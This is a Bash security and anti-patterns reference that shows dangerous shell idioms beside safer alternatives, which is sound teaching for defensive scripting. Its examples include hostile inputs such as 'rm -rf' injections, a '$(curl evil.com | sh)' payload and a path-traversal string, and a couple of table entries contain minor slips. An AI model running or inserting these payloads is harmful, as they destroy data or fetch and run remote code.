# Security & Anti-Patterns — Deep Reference

> Bash makes it easy to write insecure code. This file catalogs the dangerous
> patterns and shows the safe alternatives.

## Table of Contents

1. [`eval` — almost always wrong](#1-eval--almost-always-wrong)
2. [Indirect expansion — the safe alternative](#2-indirect-expansion--the-safe-alternative)
3. [Command injection via unquoted input](#3-command-injection-via-unquoted-input)
4. [`IFS` manipulation](#4-ifs-manipulation)
5. [Temp files and dirs](#5-temp-files-and-dirs)
6. [`mktemp` patterns](#6-mktemp-patterns)
7. [Path traversal](#7-path-traversal)
8. [File descriptor leaks](#8-file-descriptor-leaks)
9. [`sudo` and redirection](#9-sudo-and-redirection)
10. [Reading passwords and secrets](#10-reading-passwords-and-secrets)
11. [Race conditions (TOCTOU)](#11-race-conditions-toctou)
12. [SUID/SGID](#12-suidsgid)
13. [`set` flags as defense-in-depth](#13-set-flags-as-defense-in-depth)
14. [Forbidden patterns summary](#14-forbidden-patterns-summary)

---

## 1. `eval` — almost always wrong

**Rule.** Treat any `eval` as a high-severity finding requiring written
justification.

**Why.** `eval` runs its argument as a shell command. If any part of that
argument comes from user input (args, env, files, network), you have a
command injection vulnerability.

### The classic injection

```bash
# User runs: script.sh 'foo; rm -rf $HOME'
eval "echo $1"
# Runs: echo foo; rm -rf $HOME
```

### Even "safe-looking" evals are dangerous

```bash
# User runs: script.sh '$(curl evil.com | sh)'
eval "result=$1"
```

### When eval might be OK (rare)

- You fully control every byte of the eval'd string (no user input)
- You're implementing a shell-like DSL where command execution is the feature
- You've validated the input against a strict whitelist regex

Even then, prefer the alternatives below.

---

## 2. Indirect expansion — the safe alternative

### `${!var}` for variable variables

If you need "the variable whose name is in `$var`", use indirect expansion:

```bash
# BAD — eval injection risk
eval "value=\$$var_name"

# GOOD — indirect expansion (bash 2.0+)
value="${!var_name}"
```

### `declare -n` for namerefs (bash 4.3+)

```bash
# Pass an array by name to a function
process_array() {
  local -n arr_ref=$1
  for x in "${arr_ref[@]}"; do
    echo "$x"
  done
}

process_array my_files   # passes the array named "my_files"
```

### Arrays of commands (instead of eval)

```bash
# BAD — eval to run a command from a variable
cmd="docker run --rm alpine sh"
eval "$cmd"

# GOOD — array of command + args
cmd=(docker run --rm alpine sh)
"${cmd[@]}"

# GOOD — with dynamic args
cmd=(docker run --rm)
[[ -n "$VERBOSE" ]] && cmd+=(--verbose)
cmd+=(alpine sh)
"${cmd[@]}"
```

### `printf -v` for dynamic variable assignment

```bash
# BAD — eval to set a variable dynamically
eval "${var_name}=value"

# GOOD — printf -v
printf -v "$var_name" '%s' "value"
```

---

## 3. Command injection via unquoted input

### The unquoted variable

```bash
# User runs: script.sh '; rm -rf /'
files=$1
for f in $files; do   # BAD — unquoted, splits and globs
  process "$f"
done
# Iterates: process ";", process "rm", process "-rf", process "/"
```

### The unquoted command substitution

```bash
# BAD — $(cmd) output is word-split and globbed
for f in $(ls); do
  process "$f"
done
# A file named "foo; rm -rf /" would cause injection in `process "$f"`
# if process calls eval or system() internally
```

### Defense: always quote

```bash
for f in "$@"; do         # quoted
  process "$f"
done
```

### Defense: validate input against a whitelist

```bash
case "$1" in
  dev|staging|prod) environment="$1" ;;
  *) err "Invalid environment: $1"; exit 2 ;;
esac
```

### Defense: use `[[ =~ ]]` for regex validation

```bash
if [[ ! "$1" =~ ^[a-zA-Z0-9_-]+$ ]]; then
  err "Invalid identifier: $1"
  exit 2
fi
```

---

## 4. `IFS` manipulation

### `IFS=$'\n\t'` as defense-in-depth

```bash
set -euo pipefail
IFS=$'\n\t'
```

This makes unquoted expansions split on newlines and tabs but **not** spaces.
Even if you forget to quote, you won't get space-based word-splitting bugs.

### When you need a custom IFS

```bash
# Split a CSV line on commas
IFS=, read -ra fields <<< "alice,alice@example.com,30"

# Inside a function — restore IFS after
parse_csv() {
  local old_ifs="$IFS"
  IFS=,
  read -ra fields <<< "$1"
  IFS="$old_ifs"
  # ...
}
```

### Dangerous: setting IFS globally for the whole script

```bash
# BAD — changes IFS for all subsequent commands
IFS=:
echo "$PATH"   # now prints PATH with newlines between dirs
```

### Safe: scope IFS to a single command

```bash
# GOOD — IFS only set for this read
IFS=, read -ra fields <<< "a,b,c"

# GOOD — IFS set in a subshell
(
  IFS=,
  for x in $csv_line; do
    echo "$x"
  done
)
```

---

## 5. Temp files and dirs

**Rule.** Always use `mktemp` for temp files. Always `trap` cleanup on EXIT.

### BAD patterns

```bash
# Predictable name — race condition / symlink attack
tmp="/tmp/myapp.$$"
echo "data" > "$tmp"
# ... forgets to rm "$tmp" on error ...

# Insecure permissions — world-readable
tmp="/tmp/myapp.tmp"
echo "$SECRET" > "$tmp"
```

### GOOD patterns

```bash
# Temp file (mktemp creates with 0600 perms by default)
tmpfile="$(mktemp)"
trap 'rm -f "$tmpfile"' EXIT
echo "data" > "$tmpfile"

# Temp directory
tmpdir="$(mktemp -d)"
trap 'rm -rf "$tmpdir"' EXIT
# Use "$tmpdir/foo", "$tmpdir/bar", etc.
```

### Multiple temp files

```bash
CLEANUP_FILES=()
cleanup() {
  (( ${#CLEANUP_FILES[@]} )) && rm -f "${CLEANUP_FILES[@]}" 2>/dev/null
}
trap cleanup EXIT

CLEANUP_FILES+=( "$(mktemp)" )
CLEANUP_FILES+=( "$(mktemp)" )
```

### Custom temp dir prefix

```bash
tmpdir="$(mktemp -d -t myapp.XXXXXX)"
# -t myapp.XXXXXX creates /tmp/myapp.XXXXXX/ with random suffix
```

### mktemp on macOS

macOS `mktemp` requires the `-t` flag with a template:

```bash
# Cross-platform
tmpfile="$(mktemp 2>/dev/null || mktemp -t myapp)"
```

---

## 6. `mktemp` patterns

### Read-only tmp file (for storing secrets)

```bash
tmpfile="$(mktemp)"
chmod 600 "$tmpfile"
echo "$API_KEY" > "$tmpfile"
# Use...
rm -f "$tmpfile"
```

### Atomic file replacement

```bash
# Write to temp, then atomically rename
target="/etc/myapp/config.conf"
tmpfile="$(mktemp)"
trap 'rm -f "$tmpfile"' EXIT

generate_config > "$tmpfile"

# Atomic on POSIX filesystems
mv "$tmpfile" "$target"
```

### Trap is essential

```bash
# Without trap, tmp file leaks on any exit:
tmpfile="$(mktemp)"
false    # set -e exits here
rm "$tmpfile"   # never runs
```

---

## 7. Path traversal

### Validate paths don't escape a root

```bash
# BAD — user could pass "../../etc/passwd"
file="$1"
cat "$base_dir/$file"

# GOOD — canonicalize and check
file="$1"
real_path="$(realpath -m "$base_dir/$file")"  # -m allows non-existent
real_base="$(realpath "$base_dir")"

if [[ "$real_path" != "$real_base"/* ]]; then
  err "Path escapes base directory: $file"
  exit 2
fi

cat "$real_path"
```

### Sanitize filenames

```bash
sanitize() {
  # Remove anything that's not alphanumeric, dot, dash, or underscore
  local input="$1"
  printf '%s' "$input" | tr -cd '[:alnum:]._-'
}

safe_name="$(sanitize "$user_input")"
```

### Don't trust user input for paths

```bash
# BAD — user controls the path
output_file="$1"
echo "results" > "$output_file"

# GOOD — construct path from validated components
case "$1" in
  ""|*/*|*..*) err "Invalid filename: $1"; exit 2 ;;
esac
output_file="$OUTPUT_DIR/$1"
echo "results" > "$output_file"
```

---

## 8. File descriptor leaks

### Close FDs you don't need

```bash
# BAD — FD 3 stays open in child processes
exec 3< "$file"
some_command   # inherits FD 3

# GOOD — close after use
exec 3< "$file"
some_command 3>&-
exec 3<&-
```

### Redirect stdin from /dev/null for daemons

```bash
# Prevent the script from hanging on stdin reads
some_command </dev/null
```

### Use `>` carefully — `noclobber`

```bash
set -o noclobber   # prevent overwriting existing files

# Force overwrite with >| (note: | not the OR operator)
echo "data" >| "$file"
```

---

## 9. `sudo` and redirection

### The sudo redirection trap

```bash
# BAD — sudo applies to echo, not to >. The > runs as the calling user.
sudo echo "config" > /etc/myapp.conf
# Result: permission denied on the redirect

# GOOD — pipe to sudo tee
echo "config" | sudo tee /etc/myapp.conf > /dev/null

# GOOD — sudo the whole bash
sudo bash -c 'echo "config" > /etc/myapp.conf'

# GOOD — sudo cp from a temp file
tmp="$(mktemp /tmp/myapp.conf.XXXXXX)"
echo "config" > "$tmp"
sudo cp "$tmp" /etc/myapp.conf
rm -f "$tmp"
```

### sudo with heredoc

```bash
sudo tee /etc/myapp.conf > /dev/null <<EOF
[main]
debug = true
port = 8080
EOF
```

---

## 10. Reading passwords and secrets

### Don't echo what the user types

```bash
# Read a password silently
read -s -p "Password: " password
echo   # newline after the prompt
```

### Don't pass secrets on the command line

```bash
# BAD — visible in `ps` and shell history
mysql -u root -p"secret" -e "SELECT 1"

# GOOD — use stdin or env (env is still visible in /proc/PID/environ on Linux)
mysql -u root -p <<< "SELECT 1"   # password prompted interactively

# Or via my.cnf:
mysql --defaults-file=/etc/mysql/admin.cnf -e "SELECT 1"
# Where /etc/mysql/admin.cnf has 0600 perms and contains [client] password=...
```

### Don't write secrets to disk unencrypted

```bash
# BAD — secret in plaintext on disk
echo "$API_KEY" > ~/.myapp_key

# BETTER — use OS keychain (macOS) or secret-tool (Linux)
secret="$(security find-generic-password -s myapp -a "$USER" -w)"   # macOS
secret="$(secret-tool lookup service myapp account "$USER")"        # Linux
```

### Scrub secrets from variables

```bash
# After using a secret, blank the variable
password=""
```

(Bash can't truly scrub memory — the value may persist in process memory
until overwritten — but it's better than nothing.)

---

## 11. Race conditions (TOCTOU)

**Time-Of-Check to Time-Of-Use**: check a condition, then act on it, but the
state changes between check and act.

### The classic TOCTOU

```bash
# BAD — file could be created/removed between check and use
if [[ ! -e "$file" ]]; then
  # File doesn't exist... or does it now?
  echo "data" > "$file"   # might overwrite a file someone just created
fi

# GOOD — use set -C (noclobber) to atomically fail if exists
set -C
if ! echo "data" > "$file" 2>/dev/null; then
  err "File already exists: $file"
  exit 1
fi
set +C
```

### mkdir as a lock

```bash
# Atomic test-and-set via mkdir
lockdir="/tmp/myapp.lock"
if ! mkdir "$lockdir" 2>/dev/null; then
  err "Another instance is already running"
  exit 1
fi
trap 'rmdir "$lockdir" 2>/dev/null' EXIT
```

### flock for proper locking

```bash
# Acquire exclusive lock on a file
exec 200> /tmp/myapp.lock
if ! flock -n 200; then
  err "Could not acquire lock"
  exit 1
fi
# Lock held for the life of FD 200
```

---

## 12. SUID/SGID

**Rule.** SUID and SGID are forbidden on shell scripts. (Google guide.)

**Why.** Shell scripts are trivially exploitable when run with elevated
privileges:
- `IFS` manipulation
- `PATH` hijacking
- Symlink attacks
- Race conditions
- Most shells drop SUID anyway

### Use `sudo` instead

```bash
# Run the whole script with sudo
sudo bash script.sh

# Or specific commands inside the script:
sudo systemctl restart myapp
```

### If you really need elevated execution

Write a small C/Go binary that's SUID, and have it exec your script with
the right environment scrubbed.

---

## 13. `set` flags as defense-in-depth

```bash
set -Eeuo pipefail
IFS=$'\n\t'
shopt -s inherit_errexit 2>/dev/null || true
```

| Flag       | Security benefit                                              |
|------------|---------------------------------------------------------------|
| `-e`       | Stops on first error — prevents cascading damage             |
| `-u`       | Catches typos like `$FOO` instead of `$FOO` — prevents `rm -rf $FOO/` becoming `rm -rf /` |
| `-o pipefail` | Catches pipeline failures — prevents silent data corruption |
| `-E`       | ERR trap fires in functions — better error visibility        |
| `IFS=$'\n\t'` | Even if you forget to quote, no word-split on spaces      |
| `inherit_errexit` | `set -e` works in `$(...)`                          |

---

## 14. Forbidden patterns summary

### Hard-forbidden (treat as Critical in review)

| Pattern                                    | Why                                  | Fix                            |
|--------------------------------------------|--------------------------------------|--------------------------------|
| `eval "$user_input"`                       | Command injection                    | `${!var}` or arrays            |
| `#!/bin/sh` with bashisms                  | Silent failures on dash              | `#!/usr/bin/env bash`          |
| SUID on shell scripts                      | Trivially exploitable                | Use `sudo`                     |
| `sudo cmd > /root/file`                    | Redirection runs as caller           | `cmd \| sudo tee file`         |
| `for f in $(find ...)`                     | Breaks on spaces, newlines           | `find -print0 \| while read -d ''` |
| `rm -rf "$VAR/"` with unset `$VAR`         | Becomes `rm -rf /`                   | `set -u`, `${VAR:-}` guard     |
| `chmod 777`                                | World-writable                      | Use minimum needed perms       |
| `curl ... \| sh` (without verification)    | Remote code execution                | Download, verify checksum, then run |

### Soft-forbidden (treat as Error in review)

| Pattern                                    | Why                                  | Fix                            |
|--------------------------------------------|--------------------------------------|--------------------------------|
| `local var="$(cmd)"`                       | Masks exit code                      | Split declaration              |
| Unquoted `$var`                            | Word splitting, globbing             | Quote: `"$var"`                |
| `which foo`                                | Non-standard, external               | `command -v foo`               |
| `echo -e`                                  | Non-portable                         | `printf`                       |
| `[[ $x > 3 ]]`                             | Lexicographic, not numeric           | `(( x > 3 ))`                  |
| `[ "$x" = "y" ]`                           | Less safe than `[[`                  | `[[ $x == "y" ]]`              |
| `let i++`                                  | Old form                             | `(( ++i ))`                    |
| `$[2+2]`                                   | Deprecated arithmetic                | `$(( 2 + 2 ))`                 |
| Backticks `` `cmd` ``                      | Hard to nest                         | `$(cmd)`                       |
| `egrep` / `fgrep`                          | Deprecated                           | `grep -E` / `grep -F`          |
| `cat file \| grep pat`                     | Useless cat (SC2002)                 | `grep pat file`                |
| `ls \| grep`                               | Fragile filename parsing             | Glob or `find`                 |

### Style issues (treat as Warning in review)

| Pattern                                    | Why                                  | Fix                            |
|--------------------------------------------|--------------------------------------|--------------------------------|
| `function name() {`                        | Inconsistent (ksh+POSIX mix)         | `name() {`                     |
| `while [ "$1" != "" ]`                     | Less idiomatic                       | `while (( $# ))`               |
| Tabs for indentation                       | Google says 2 spaces                 | `shfmt -i 2 -w`                |
| Lines > 80 chars                           | Google says 80 max                   | Refactor or here-doc           |
| `# TODO: fix later`                        | Missing owner                        | `# TODO(name): description`    |

---

## Quick security checklist

- [ ] No `eval` without written justification
- [ ] All user input validated against whitelist or regex
- [ ] All expansions quoted: `"${var}"`, `"$(cmd)"`, `"${arr[@]}"`
- [ ] `set -Eeuo pipefail` in body
- [ ] `IFS=$'\n\t'` after set
- [ ] `trap cleanup EXIT` for all temp files
- [ ] `mktemp` for all temp files (never predictably-named)
- [ ] No `sudo cmd > /root/file` (use `tee`)
- [ ] No SUID/SGID on the script
- [ ] Secrets read via `read -s` or OS keychain
- [ ] No secrets on command line (visible in `ps`)
- [ ] File permissions minimal (0600 for secrets, 0750 for executables)
- [ ] `find -print0` + `read -r -d ''` for find iteration
- [ ] TOCTOU avoided via `mkdir` lock, `flock`, or `set -C`

---

*End of security and anti-patterns reference.*
